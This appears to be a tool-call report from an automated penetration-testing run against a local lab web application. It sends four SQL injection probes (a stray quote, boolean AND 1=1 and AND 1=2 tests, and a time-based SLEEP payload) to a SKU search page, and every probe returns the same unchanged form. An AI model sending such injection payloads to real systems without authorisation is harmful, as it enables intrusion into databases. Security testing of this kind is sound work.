# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_payloads_search
- **Call ID**: 3Ecd3zfQNDGhBtuB98UkcPia2P1

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:8081
concurrent: 1
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
paths: |-
    /sku_search.php?search='
    /sku_search.php?search=test'+AND+1%3D1--
    /sku_search.php?search=test'+AND+1%3D2--
    /sku_search.php?search=test'+AND+SLEEP(3)--
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 1, Delay: 0.00s, Timeout: 15s
[info] Starting sequential batch requests...
[info] [1/4] /sku_search.php?search=' -> Status: 200, Size: 340 bytes
[info] [2/4] /sku_search.php?search=test'+AND+1%3D1-- -> Status: 200, Size: 340 bytes
[info] [3/4] /sku_search.php?search=test'+AND+1%3D2-- -> Status: 200, Size: 340 bytes
[info] [4/4] /sku_search.php?search=test'+AND+SLEEP(3)-- -> Status: 200, Size: 340 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2779761021.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /sku_search.php?search='
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:13:17 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #2 ---
Path: /sku_search.php?search=test'+AND+1%3D1--
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:13:17 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #3 ---
Path: /sku_search.php?search=test'+AND+1%3D2--
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:13:17 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>


--- Request #4 ---
Path: /sku_search.php?search=test'+AND+SLEEP(3)--
Status: 200
Size: 340 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:13:17 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /sku_search.php?search='                           200      340       
[info] 2      /sku_search.php?search=test'+AND+1%3D1--           200      340       
[info] 3      /sku_search.php?search=test'+AND+1%3D2--           200      340       
[info] 4      /sku_search.php?search=test'+AND+SLEEP(3)--        200      340       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
